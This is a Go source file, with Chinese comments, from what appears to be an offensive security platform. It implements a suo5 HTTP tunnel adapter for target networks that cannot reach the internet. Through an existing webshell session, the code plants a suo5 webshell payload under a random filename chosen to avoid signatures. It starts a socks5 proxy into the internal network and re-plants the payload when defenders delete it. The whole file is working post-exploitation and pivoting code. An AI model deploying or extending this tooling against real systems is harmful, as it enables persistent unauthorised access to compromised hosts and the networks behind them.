// suo5.go 是「目标无出网」场景的隧道适配器（红日3 复盘最大缺口：出网全 filtered
// 时 chisel 反向隧道无解）。suo5 是 HTTP 隧道：单文件 webshell payload 投到目标
// 可 Web 访问路径，平台侧 suo5 CLI 经【入向】HTTP 与 payload 协商出 socks5——
// 完全不依赖目标出网，只要立足点 webshell 活着、平台能直连目标 Web 口即可。
//
// 与 chisel 适配器共用台账/端口池/巡检/重拉骨架（adapter 字段区分），差异层：
//  1. 无目标侧进程：payload 由目标 Web 容器执行，平台侧只有 suo5 CLI 一个进程
//     （记 ServerPID,procs 台账同一套）;
//  2. socks5 入口必带 --auth 鉴权（CLI 只认命令行，无 env 选项——平台信任域内
//     ps 可见，入口绑 127.0.0.1，取舍注释在此）;
//  3. 重拉即重投：目标 payload 被删后，deploySuo5Into 会重新写入，天然覆盖
//     「payload 被删则重投」。
package tunnel

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	urlpkg "net/url"
	"os"
	"os/exec"
	"path"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/session"
)

// AdapterSuo5 是台账 adapter 字段的 suo5 取值。
const AdapterSuo5 = "suo5"

// suo5UpWait 是旧版固定的启动等待上限，保留供兼容参考；实际部署已改用
// suo5StartupWait（按请求 timeout/retry 自适应，范围 15s-60s）。
const suo5UpWait = 30 * time.Second

// suo5 CLI 的扩展参数默认值与校验边界（与 suo5 v2.2.0 的旗标语义对齐）。
// 默认值刻意与旧适配器行为一致：不传新参数时等价于 mode=auto、method=POST、
// timeout=5s、retry=1。
const (
	Suo5DefaultTimeout = 5
	Suo5DefaultRetry   = 1
	Suo5DefaultMode    = "auto"
	Suo5DefaultMethod  = "POST"
	Suo5MinTimeout     = 1
	Suo5MaxTimeout     = 300
	Suo5MinRetry       = 0
	Suo5MaxRetry       = 10
	Suo5MaxHeaders     = 5
	Suo5MaxHeaderBytes = 1000
	Suo5MaxUABytes     = 512
	Suo5MaxProxyBytes  = 2048
	Suo5MaxTargetBytes = 8192
)

// suo5 自适应等待的上下限与基准（公式：min(60s, max(15s, 5s, timeout*(retry+1)+5s))）。
const (
	suo5WaitMin  = 15 * time.Second
	suo5WaitMax  = 60 * time.Second
	suo5WaitBase = 5 * time.Second
)

// suo5StartupWait 计算等待 suo5 CLI 完成握手并拉起本地 socks 监听的预算。
// 请求越慢/重试越多，握手与建连耗时越长：timeout 秒 × (retry+1) 次尝试 + 5s 余量，
// 下限 15s（覆盖回环握手与自测连接），上限 60s（避免慢目标拖死部署）。
// 非正/越界入参先按默认值与校验边界收敛：timeout<=0→5，retry<0→1，
// timeout>300→300，retry>10→10。旧计划（两字段均为 0）因此得到 15s。
func suo5StartupWait(timeoutSec, retry int) time.Duration {
	if timeoutSec <= 0 {
		timeoutSec = Suo5DefaultTimeout
	}
	if timeoutSec > Suo5MaxTimeout {
		timeoutSec = Suo5MaxTimeout
	}
	if retry < 0 {
		retry = Suo5DefaultRetry
	}
	if retry > Suo5MaxRetry {
		retry = Suo5MaxRetry
	}
	est := time.Duration(timeoutSec*(retry+1)+5) * time.Second
	d := suo5WaitBase
	if est > d {
		d = est
	}
	if d < suo5WaitMin {
		d = suo5WaitMin
	}
	if d > suo5WaitMax {
		d = suo5WaitMax
	}
	return d
}

// Suo5PlanOpts 是 suo5 计划生成输入。端口分配与绑定检查由调用方注入，
// 保持组装逻辑纯函数可测。
type Suo5PlanOpts struct {
	TaskID       int64
	ViaSessionID int64
	ShellURL     string // 立足点 webshell URL(payload 写同目录、URL 换文件名）
	SessionKind  string // sess.Kind()(http_php/http_phpcmd/http_jsp/http_aspx/http_*enc)
	VerifyAddr   string // 决定性验证目标（webshell host:port，宿主自身必可达）
	PortMin      int
	PortMax      int
	UsedPorts    map[int]bool
	CanListen    func(port int) bool
	DataDir      string // 平台侧隧道工作目录（日志）
	// 扩展的 suo5 CLI 选项。零值等价于默认（mode=auto/method=POST/timeout=5/retry=1）。
	// 注意 retry=0 是合法显式值：调用方要表达「显式 0 次重试」时必须同时给出
	// TimeoutSec（server 层总是填好两项默认值），否则零值对按旧计划缺省处理。
	TimeoutSec       int
	Retry            int
	Mode             string
	Method           string
	Headers          map[string]string
	HeaderJSON       string
	UA               string
	NoGzip           bool
	NoBrowserHeaders bool
	Debug            bool
	Proxy            string
}

// Suo5PayloadFile 按会话类型选 payload 文件名：jsp→suo5.jsp,php（含 phpcmd
// 命令马、phpenc 加密马——加密马是传输层加密，目标仍跑明文 PHP)→suo5.php,
// aspx→suo5.aspx。纯函数。
func Suo5PayloadFile(kind string) (string, error) {
	s := strings.ToLower(strings.TrimSpace(kind))
	s = strings.TrimPrefix(s, "http_")
	s = strings.TrimSuffix(s, "enc")
	s = strings.TrimSuffix(s, "cmd")
	switch s {
	case "php":
		return "suo5.php", nil
	case "jsp":
		return "suo5.jsp", nil
	case "aspx":
		return "suo5.aspx", nil
	}
	return "", fmt.Errorf("会话类型 %q 无对应 suo5 payload（支持 php/jsp/aspx)", kind)
}

// Suo5PayloadURL 由 webshell URL 换文件名得 payload URL（同目录）。查询串清掉
// （马 URL 可能带参数，换文件后无意义）。纯函数。
func Suo5PayloadURL(shellURL, name string) (string, error) {
	u, err := urlpkg.Parse(shellURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "", fmt.Errorf("非法 webshell URL %q", shellURL)
	}
	dir := path.Dir(u.Path)
	if dir == "." || dir == "" {
		dir = "/"
	}
	u.Path = path.Join(dir, name)
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

// Suo5Options 是 suo5 CLI 的扩展参数集合，交由 Suo5ArgsWith 校验并组装 argv。
type Suo5Options struct {
	TimeoutSec       int
	Retry            int
	Mode             string
	Method           string
	Headers          map[string]string
	HeaderJSON       string
	UA               string
	NoGzip           bool
	NoBrowserHeaders bool
	Debug            bool
	Proxy            string
}

// Suo5Args 保留旧的调用形态：-t/-l/--auth 三个既有参数位置不变，并在其后追加
// 默认的 --mode auto --method POST --timeout 5 --retry 1（等价于不传扩展参数时
// suo5 CLI 自身的默认行为）。需要扩展参数请用 Suo5ArgsWith。
func Suo5Args(payloadURL string, port int, user, pass string) []string {
	args, err := Suo5ArgsWith(payloadURL, port, user, pass, Suo5Options{})
	if err == nil {
		return args
	}
	// 旧签名不能返回错误：非法 URL/端口/凭据时退回旧的基础形式，由调用方
	// （PlanSuo5/Deploy）给出具体校验错误。
	return []string{
		"-t", payloadURL,
		"-l", "127.0.0.1:" + strconv.Itoa(port),
		"--auth", user + ":" + pass,
	}
}

// Suo5ArgsWith 校验扩展选项并组装完整的 suo5 CLI 参数。
// 基础三参数保持 -t <url> -l 127.0.0.1:<port> --auth user:pass；随后固定输出
// --mode/--method/--timeout/--retry，再按需追加 --proxy、每个 --header、--ua、
// --debug、--no-gzip、--no-browser-headers。纯函数。
func Suo5ArgsWith(payloadURL string, port int, user, pass string, o Suo5Options) ([]string, error) {
	if port <= 0 || port > 65535 {
		return nil, fmt.Errorf("socks 入口端口非法： %d", port)
	}
	if strings.TrimSpace(user) == "" || strings.TrimSpace(pass) == "" {
		return nil, fmt.Errorf("auth 用户名/口令不能为空")
	}
	if strings.ContainsAny(user+pass, "\r\n") || strings.Contains(user, ":") {
		return nil, fmt.Errorf("auth 格式非法（禁止 CR/LF，用户名不能含冒号）")
	}
	target, err := validateSuo5Target(payloadURL)
	if err != nil {
		return nil, err
	}
	norm, err := normalizeSuo5Options(o)
	if err != nil {
		return nil, err
	}
	headers, err := parseSuo5HeaderLines(norm.Headers, norm.HeaderJSON)
	if err != nil {
		return nil, err
	}
	args := []string{
		"-t", target,
		"-l", "127.0.0.1:" + strconv.Itoa(port),
		"--auth", user + ":" + pass,
		"--mode", norm.Mode,
		"--method", norm.Method,
		"--timeout", strconv.Itoa(norm.TimeoutSec),
		"--retry", strconv.Itoa(norm.Retry),
	}
	if norm.Proxy != "" {
		args = append(args, "--proxy", norm.Proxy)
	}
	for _, h := range headers {
		args = append(args, "--header", h)
	}
	if norm.UA != "" {
		args = append(args, "--ua", norm.UA)
	}
	if norm.Debug {
		args = append(args, "--debug")
	}
	if norm.NoGzip {
		args = append(args, "--no-gzip")
	}
	if norm.NoBrowserHeaders {
		args = append(args, "--no-browser-headers")
	}
	return args, nil
}

// normalizeSuo5Options 填充缺省值并校验全部扩展字段。零值的 TimeoutSec/Retry 对
// 按旧计划缺省（5/1）处理；只要其中任一非零，timeout 缺省仍为 5，retry=0 则作为
// 显式值保留（server 层总是同时传入两项默认值，故 retry=0 可被表达）。
func normalizeSuo5Options(o Suo5Options) (Suo5Options, error) {
	if o.TimeoutSec == 0 && o.Retry == 0 {
		o.TimeoutSec, o.Retry = Suo5DefaultTimeout, Suo5DefaultRetry
	}
	if o.TimeoutSec == 0 {
		o.TimeoutSec = Suo5DefaultTimeout
	}
	if o.TimeoutSec < Suo5MinTimeout || o.TimeoutSec > Suo5MaxTimeout {
		return o, fmt.Errorf("timeout 必须在 %d-%d 秒之间，得到 %d", Suo5MinTimeout, Suo5MaxTimeout, o.TimeoutSec)
	}
	if o.Retry < Suo5MinRetry || o.Retry > Suo5MaxRetry {
		return o, fmt.Errorf("retry 必须在 %d-%d 之间，得到 %d", Suo5MinRetry, Suo5MaxRetry, o.Retry)
	}
	mode := strings.ToLower(strings.TrimSpace(o.Mode))
	if mode == "" {
		mode = Suo5DefaultMode
	}
	switch mode {
	case "auto", "full", "half", "classic":
	default:
		return o, fmt.Errorf("mode 仅支持 auto/full/half/classic，得到 %q", o.Mode)
	}
	o.Mode = mode
	method := strings.ToUpper(strings.TrimSpace(o.Method))
	if method == "" {
		method = Suo5DefaultMethod
	}
	if method != "GET" && method != "POST" {
		return o, fmt.Errorf("method 仅支持 GET/POST，得到 %q", o.Method)
	}
	o.Method = method
	proxy, err := validateSuo5Proxy(o.Proxy)
	if err != nil {
		return o, err
	}
	o.Proxy = proxy
	ua, err := validateSuo5UA(o.UA)
	if err != nil {
		return o, err
	}
	o.UA = ua
	o.HeaderJSON = strings.TrimSpace(o.HeaderJSON)
	if _, err := parseSuo5HeaderLines(o.Headers, o.HeaderJSON); err != nil {
		return o, err
	}
	if o.Headers != nil {
		cp := make(map[string]string, len(o.Headers))
		for k, v := range o.Headers {
			cp[k] = v
		}
		o.Headers = cp
	}
	return o, nil
}

// validateSuo5Target 校验 -t 目标 URL：只接受带主机名的 http/https，禁止 CR/LF。
func validateSuo5Target(target string) (string, error) {
	target = strings.TrimSpace(target)
	if target == "" {
		return "", fmt.Errorf("suo5 target URL 不能为空")
	}
	if len(target) > Suo5MaxTargetBytes {
		return "", fmt.Errorf("suo5 target URL 过长（%d > %d 字节）", len(target), Suo5MaxTargetBytes)
	}
	if strings.ContainsAny(target, "\r\n") {
		return "", fmt.Errorf("suo5 target URL 不允许包含 CR/LF")
	}
	u, err := urlpkg.Parse(target)
	if err != nil || u.Host == "" || u.Hostname() == "" {
		return "", fmt.Errorf("非法 suo5 target URL %q", target)
	}
	switch strings.ToLower(u.Scheme) {
	case "http", "https":
	default:
		return "", fmt.Errorf("suo5 target 仅支持 http/https，得到 %q", u.Scheme)
	}
	return target, nil
}

// validateSuo5Proxy 校验上游代理：只接受 http/https/socks5/socks5h 且必须有主机名。
func validateSuo5Proxy(proxy string) (string, error) {
	proxy = strings.TrimSpace(proxy)
	if proxy == "" {
		return "", nil
	}
	if len(proxy) > Suo5MaxProxyBytes {
		return "", fmt.Errorf("proxy 过长（%d > %d 字节）", len(proxy), Suo5MaxProxyBytes)
	}
	if strings.ContainsAny(proxy, "\r\n") {
		return "", fmt.Errorf("proxy 不允许包含 CR/LF")
	}
	u, err := urlpkg.Parse(proxy)
	if err != nil || u.Hostname() == "" {
		return "", fmt.Errorf("proxy 必须是合法 URL（如 socks5://127.0.0.1:7890），得到 %q", proxy)
	}
	switch strings.ToLower(u.Scheme) {
	case "http", "https", "socks5", "socks5h":
	default:
		return "", fmt.Errorf("proxy 仅支持 http、https、socks5、socks5h，得到 %q", u.Scheme)
	}
	return proxy, nil
}

// validateSuo5UA 校验 User-Agent 长度与换行/控制字符。
func validateSuo5UA(ua string) (string, error) {
	ua = strings.TrimSpace(ua)
	if ua == "" {
		return "", nil
	}
	if len(ua) > Suo5MaxUABytes {
		return "", fmt.Errorf("ua 过长（%d > %d 字节）", len(ua), Suo5MaxUABytes)
	}
	for i := 0; i < len(ua); i++ {
		if ua[i] < 0x20 || ua[i] == 0x7f {
			return "", fmt.Errorf("ua 含控制字符/CR/LF，拒绝")
		}
	}
	return ua, nil
}

// parseSuo5HeaderLines 把结构化 Headers 对象与原始 HeaderJSON 合并成有序的
// "Name: Value" 列表。对象键按字典序输出以保证 argv 稳定；总计最多 5 条，
// 每条 ≤1000 字节、必须含冒号、禁止 CR/LF。
func parseSuo5HeaderLines(headers map[string]string, headerJSON string) ([]string, error) {
	var lines []string
	if len(headers) > 0 {
		keys := make([]string, 0, len(headers))
		for k := range headers {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		for _, k := range keys {
			name := strings.TrimSpace(k)
			if err := validateSuo5HeaderName(name); err != nil {
				return nil, err
			}
			lines = append(lines, name+": "+strings.TrimSpace(headers[k]))
		}
	}
	if raw := strings.TrimSpace(headerJSON); raw != "" {
		parsed, err := parseSuo5HeaderJSON(raw)
		if err != nil {
			return nil, err
		}
		lines = append(lines, parsed...)
	}
	if len(lines) > Suo5MaxHeaders {
		return nil, fmt.Errorf("header 最多 %d 条（当前 %d 条）", Suo5MaxHeaders, len(lines))
	}
	out := make([]string, 0, len(lines))
	for _, line := range lines {
		if err := validateSuo5HeaderLine(line); err != nil {
			return nil, err
		}
		out = append(out, strings.TrimSpace(line))
	}
	return out, nil
}

// parseSuo5HeaderJSON 解析原始请求头字符串：JSON 对象、JSON 字符串数组、
// 单个 JSON 字符串或裸的 "Name: Value" 单条头。其余形态一律报错。
func parseSuo5HeaderJSON(raw string) ([]string, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw == "null" {
		return nil, nil
	}
	switch raw[0] {
	case '{':
		var obj map[string]string
		if err := json.Unmarshal([]byte(raw), &obj); err != nil {
			return nil, fmt.Errorf("headers JSON 对象不合法（值必须是字符串）: %v", err)
		}
		keys := make([]string, 0, len(obj))
		for k := range obj {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		lines := make([]string, 0, len(obj))
		for _, k := range keys {
			lines = append(lines, k+": "+obj[k])
		}
		return lines, nil
	case '[':
		var arr []string
		if err := json.Unmarshal([]byte(raw), &arr); err != nil {
			return nil, fmt.Errorf("headers JSON 数组不合法（元素必须是字符串）: %v", err)
		}
		return arr, nil
	case '"':
		var s string
		if err := json.Unmarshal([]byte(raw), &s); err != nil {
			return nil, fmt.Errorf("headers JSON 字符串不合法: %v", err)
		}
		s = strings.TrimSpace(s)
		if s == "" {
			return nil, nil
		}
		return []string{s}, nil
	default:
		return []string{raw}, nil
	}
}

// validateSuo5HeaderLine 校验单条 "Name: Value"：非空、≤1000 字节、禁止 CR/LF
// 与控制字符、名称必须是合法的 HTTP token、必须含冒号。
func validateSuo5HeaderLine(line string) error {
	line = strings.TrimSpace(line)
	if line == "" {
		return fmt.Errorf("header 不能为空")
	}
	if len(line) > Suo5MaxHeaderBytes {
		return fmt.Errorf("header 过长（%d > %d 字节）", len(line), Suo5MaxHeaderBytes)
	}
	for i := 0; i < len(line); i++ {
		if line[i] < 0x20 && line[i] != '\t' {
			return fmt.Errorf("header 含控制字符/CR/LF，拒绝")
		}
	}
	idx := strings.IndexByte(line, ':')
	if idx <= 0 {
		return fmt.Errorf("header 必须使用 'Name: Value' 格式，得到 %q", line)
	}
	return validateSuo5HeaderName(strings.TrimSpace(line[:idx]))
}

// validateSuo5HeaderName 校验 HTTP 头名称：非空、≤128 字节、仅 RFC 7230 token 字符。
func validateSuo5HeaderName(name string) error {
	if name == "" {
		return fmt.Errorf("header 名称不能为空")
	}
	if len(name) > 128 {
		return fmt.Errorf("header 名称过长（%d > 128 字节）", len(name))
	}
	for i := 0; i < len(name); i++ {
		if !isHTTPTokenByte(name[i]) {
			return fmt.Errorf("header 名称含非法字符: %q", name)
		}
	}
	return nil
}

// isHTTPTokenByte 判断字节是否属于 RFC 7230 的 token 字符集。
func isHTTPTokenByte(c byte) bool {
	switch {
	case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9':
		return true
	}
	switch c {
	case '!', '#', '$', '%', '&', '\'', '*', '+', '-', '.', '^', '_', '`', '|', '~':
		return true
	}
	return false
}

// joinRemotePath 按目标侧目录形态拼路径（aspx 马在 Windows，分隔符 \)。纯函数。
func joinRemotePath(dir, name string) string {
	dir = strings.TrimRight(dir, "/\\")
	if strings.Contains(dir, "\\") {
		return dir + `\` + name
	}
	return dir + "/" + name
}

// parsePwd 从 pwd 回显取目标侧工作目录（首行非空），并拒绝要内联进 sh 的危险
// 字符（引号/反引号/$/分号）。纯函数。
func parsePwd(out string) (string, error) {
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if strings.ContainsAny(line, "'\"`$;") {
			return "", fmt.Errorf("目标侧工作目录含危险字符，拒绝内联： %q", line)
		}
		if !strings.HasPrefix(line, "/") && !strings.Contains(line, `:\`) {
			return "", fmt.Errorf("目标侧工作目录形态无法识别： %q", line)
		}
		return line, nil
	}
	return "", fmt.Errorf("pwd 回显为空（通道异常？)")
}

// remoteRemoveCmd 生成目标侧 payload 删除命令（aspx 在 Windows 用 del)。纯函数。
func remoteRemoveCmd(payloadFile, payloadPath string) string {
	if strings.HasSuffix(payloadFile, ".aspx") {
		return fmt.Sprintf(`del /f "%s"`, payloadPath)
	}
	return fmt.Sprintf("rm -f '%s'", payloadPath)
}

// PlanSuo5 生成 suo5 计划：kind 恒为 socks，平台回环 ListenPort=SocksPort 是
// socks5 入口（带 auth)。无目标侧进程、无 stage 投递、无 callback——PlatformAddr 留空。
func PlanSuo5(o *Suo5PlanOpts) (*Plan, error) {
	if o.ShellURL == "" {
		return nil, fmt.Errorf("shell_url 必填（suo5 payload 要写到 webshell 同目录）")
	}
	if _, err := validateSuo5Target(o.ShellURL); err != nil {
		return nil, fmt.Errorf("shell_url 非法： %w", err)
	}
	file, err := Suo5PayloadFile(o.SessionKind)
	if err != nil {
		return nil, err
	}
	// 扩展选项先校验/归一化再分配端口：校验失败不占用端口池。
	opts, err := normalizeSuo5Options(Suo5Options{
		TimeoutSec:       o.TimeoutSec,
		Retry:            o.Retry,
		Mode:             o.Mode,
		Method:           o.Method,
		Headers:          o.Headers,
		HeaderJSON:       o.HeaderJSON,
		UA:               o.UA,
		NoGzip:           o.NoGzip,
		NoBrowserHeaders: o.NoBrowserHeaders,
		Debug:            o.Debug,
		Proxy:            o.Proxy,
	})
	if err != nil {
		return nil, err
	}
	tag, err := randTag()
	if err != nil {
		return nil, err
	}
	user, pass, err := newAuth()
	if err != nil {
		return nil, err
	}
	name := tag + filepath.Ext(file) // 随机 8 位 hex 文件名，不落特征前缀
	payloadURL, err := Suo5PayloadURL(o.ShellURL, name)
	if err != nil {
		return nil, err
	}
	port, err := AllocatePort(o.PortMin, o.PortMax, o.UsedPorts, o.CanListen)
	if err != nil {
		return nil, err
	}
	if o.UsedPorts == nil {
		o.UsedPorts = map[int]bool{}
	}
	o.UsedPorts[port] = true
	args, err := Suo5ArgsWith(payloadURL, port, user, pass, opts)
	if err != nil {
		delete(o.UsedPorts, port)
		return nil, err
	}
	p := &Plan{
		Kind:             KindSocks,
		Adapter:          AdapterSuo5,
		TaskID:           o.TaskID,
		ViaSessionID:     o.ViaSessionID,
		ListenHost:       "127.0.0.1", // suo5 入口只绑回环
		ListenPort:       port,
		SocksPort:        port,
		AuthUser:         user,
		AuthPass:         pass,
		ServerLog:        o.DataDir + "/suo5-" + tag + ".log",
		VerifyAddr:       o.VerifyAddr,
		PayloadFile:      file,
		PayloadName:      name,
		PayloadURL:       payloadURL,
		TimeoutSec:       opts.TimeoutSec,
		Retry:            opts.Retry,
		Mode:             opts.Mode,
		Method:           opts.Method,
		Headers:          opts.Headers,
		HeaderJSON:       opts.HeaderJSON,
		UA:               opts.UA,
		NoGzip:           opts.NoGzip,
		NoBrowserHeaders: opts.NoBrowserHeaders,
		Debug:            opts.Debug,
		Proxy:            opts.Proxy,
	}
	p.ServerArgs = args
	return p, nil
}

// deploySuo5 是 suo5 适配器的部署入口（Deploy 按 adapter 分流到这里）:建台账行 →
// 投 payload → 探 URL → 起 CLI → 决定性验证 → 标 alive；任一失败逐层回滚（含删行）。
func (m *Manager) deploySuo5(ctx context.Context, p *Plan) (*db.TunnelRecord, error) {
	bin, payloadsDir := m.suo5Config()
	if bin == "" {
		return nil, fmt.Errorf("suo5 二进制缺失：放到 data/tools/suo5、设置 GHOUL_SUO5_PATH/ARTEX_SUO5_PATH 或登记到工具注册表后重试")
	}
	if payloadsDir == "" {
		return nil, fmt.Errorf("suo5 payloads 目录缺失：放到 data/tools/suo5-payloads 或设置 GHOUL_SUO5_PAYLOADS_DIR/ARTEX_SUO5_PAYLOADS_DIR 后重试")
	}
	if p.SocksPort <= 0 {
		return nil, fmt.Errorf("计划缺 socks 入口端口（socks_port)")
	}
	sess, ok := m.sessions.Get(p.ViaSessionID)
	if !ok {
		return nil, fmt.Errorf("会话 %d 不在注册表，无法部署", p.ViaSessionID)
	}
	rec := &db.TunnelRecord{
		TaskID: p.TaskID, Kind: p.Kind, Adapter: p.Adapter,
		ListenHost: p.ListenHost, ListenPort: p.ListenPort,
		ViaSessionID: p.ViaSessionID, State: db.TunnelDeploying,
	}
	raw, _ := json.Marshal(p)
	rec.DeployParams = raw
	id, err := m.store.Create(ctx, rec)
	if err != nil {
		return nil, fmt.Errorf("台账落库失败： %w", err)
	}
	if err := m.deploySuo5Into(ctx, id, sess, p); err != nil {
		m.rollbackSuo5(ctx, id, sess, p)
		return nil, err
	}
	if err := m.store.UpdateState(ctx, id, db.TunnelAlive, ""); err != nil {
		log.Printf("[tunnel] 状态回写失败（id=%d): %v", id, err)
	}
	m.notifyState(p.TaskID)
	rec, _ = m.store.Get(ctx, id)
	return rec, nil
}

// deploySuo5Into 按层推进，每层成功即落台账（供断链重拉）。
func (m *Manager) deploySuo5Into(ctx context.Context, id int64, sess session.Session, p *Plan) error {
	bin, payloadsDir := m.suo5Config()
	if bin == "" || payloadsDir == "" {
		return fmt.Errorf("层 cli_process: suo5 运行时未就绪（二进制=%q payloads=%q）", bin, payloadsDir)
	}
	// 层 1：目标侧定位 webshell 所在目录（会话 cwd 即马的目录）并以随机名写入
	// payload(session.WriteFile 内部二进制安全分块）。
	data, err := os.ReadFile(filepath.Join(payloadsDir, p.PayloadFile))
	if err != nil {
		return fmt.Errorf("层 payload_write: 读本地 payload 失败： %w", err)
	}
	stdout, _, err := sess.Exec(ctx, "pwd", probeTimeout)
	if err != nil {
		return fmt.Errorf("层 payload_write: 目标侧定位目录失败： %w", err)
	}
	dir, err := parsePwd(stdout)
	if err != nil {
		return fmt.Errorf("层 payload_write: %w", err)
	}
	p.PayloadPath = joinRemotePath(dir, p.PayloadName)
	if err := sess.WriteFile(ctx, p.PayloadPath, data); err != nil {
		return fmt.Errorf("层 payload_write: 会话写入 %s 失败： %w", p.PayloadPath, err)
	}
	m.saveParams(ctx, id, p)

	// 层 2：平台 HTTP 直连探测 payload URL（可达且非 404;GET 不带隧道参数时
	// payload 可能回错误页，只要不是 404 就证明文件在 Web 根下生效）。
	if err := probePayloadURL(ctx, p.PayloadURL); err != nil {
		return fmt.Errorf("层 payload_url: %w", err)
	}

	// 层 3：平台侧起 suo5 CLI(--auth 必启用，口令随 deploy_params 持久化）。
	logFile, err := os.OpenFile(p.ServerLog, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
	if err != nil {
		return fmt.Errorf("层 cli_process: 日志打开失败： %w", err)
	}
	cmd := exec.Command(bin, p.ServerArgs...)
	cmd.Stdout, cmd.Stderr = logFile, logFile
	if err := cmd.Start(); err != nil {
		_ = logFile.Close()
		return fmt.Errorf("层 cli_process: 启动失败： %w", err)
	}
	p.ServerPID = cmd.Process.Pid
	m.procs[id] = cmd
	m.saveParams(ctx, id, p)
	if m.OnListenStart != nil {
		m.OnListenStart(p.ListenPort)
	}
	go func() { _ = cmd.Wait(); _ = logFile.Close() }()

	// 等 CLI 完成与 payload 的握手并起 socks 监听（suo5 起手先测连，失败会秒退）。
	// 等待预算按请求 timeout/retry 自适应：慢目标/多重重试时不能按固定 30s 误杀，
	// 快目标也不至于空等太久。旧计划字段缺失时 suo5StartupWait(0,0) 仍得 15s。
	entry := m.entryAddr(p)
	waitFn := suo5StartupWait
	if m.suo5Wait != nil {
		waitFn = m.suo5Wait
	}
	wait := waitFn(p.TimeoutSec, p.Retry)
	deadline := time.Now().Add(wait)
	up := false
	for time.Now().Before(deadline) {
		if cmd.ProcessState != nil && cmd.ProcessState.Exited() {
			return fmt.Errorf("层 cli_process: suo5 秒退（握手失败？日志 %s)", p.ServerLog)
		}
		conn, err := net.DialTimeout("tcp", entry, dialProbeEvery)
		if err == nil {
			_ = conn.Close()
			up = true
			break
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(dialProbeEvery):
		}
	}
	if !up {
		return fmt.Errorf("层 cli_process: %v 内 socks 入口 %s 未起（日志 %s)", wait, entry, p.ServerLog)
	}

	// 层 4：决定性验证——经 socks（带 auth)CONNECT webshell 宿主自身（必可达），
	// 成功才证明「payload 生效 + 隧道双向承载」。入口起 ≠ 隧道通。
	if p.VerifyAddr == "" {
		return fmt.Errorf("层 verify: 缺 verify_addr(webshell host:port)，无法做决定性验证")
	}
	if err := socks5DialAuth(entry, p.VerifyAddr, p.AuthUser, p.AuthPass, verifyTimeout); err != nil {
		return fmt.Errorf("层 verify: 经 socks CONNECT %s 失败： %w", p.VerifyAddr, err)
	}
	return nil
}

// rollbackSuo5 部署失败逐层回滚：杀 CLI（释放端口台账钩子）→ 删目标 payload →
// 删台账行。best-effort，每层失败只记日志继续收。
func (m *Manager) rollbackSuo5(ctx context.Context, id int64, sess session.Session, p *Plan) {
	log.Printf("[tunnel] suo5 部署失败逐层回滚（id=%d)", id)
	m.killServer(id, p)
	m.removePayload(ctx, sess, p)
	if err := m.store.Delete(ctx, id); err != nil {
		log.Printf("[tunnel] 台账行删除失败（id=%d): %v", id, err)
	}
}

// removePayload 经会话删目标侧 payload(best-effort)。
func (m *Manager) removePayload(ctx context.Context, sess session.Session, p *Plan) {
	if p.PayloadPath == "" {
		return
	}
	if _, _, err := sess.Exec(ctx, remoteRemoveCmd(p.PayloadFile, p.PayloadPath), probeTimeout); err != nil {
		log.Printf("[tunnel] 删除目标 payload %s 失败： %v", p.PayloadPath, err)
	}
}

// directHTTP 是平台直连 HTTP 客户端（不经环境代理——目标是内网直连地址）。
var directHTTP = &http.Client{
	Timeout:   10 * time.Second,
	Transport: &http.Transport{Proxy: nil},
}

// probePayloadURL 平台直连 GET payload URL：可达且非 404 即过。
func probePayloadURL(ctx context.Context, rawURL string) error {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawURL, nil)
	if err != nil {
		return fmt.Errorf("payload URL 非法： %w", err)
	}
	resp, err := directHTTP.Do(req)
	if err != nil {
		return fmt.Errorf("payload URL %s 不可达（平台到目标 Web 口不通？): %w", rawURL, err)
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode == http.StatusNotFound {
		return fmt.Errorf("payload URL %s 返回 404（写入目录与 URL 不同根？)", rawURL)
	}
	return nil
}
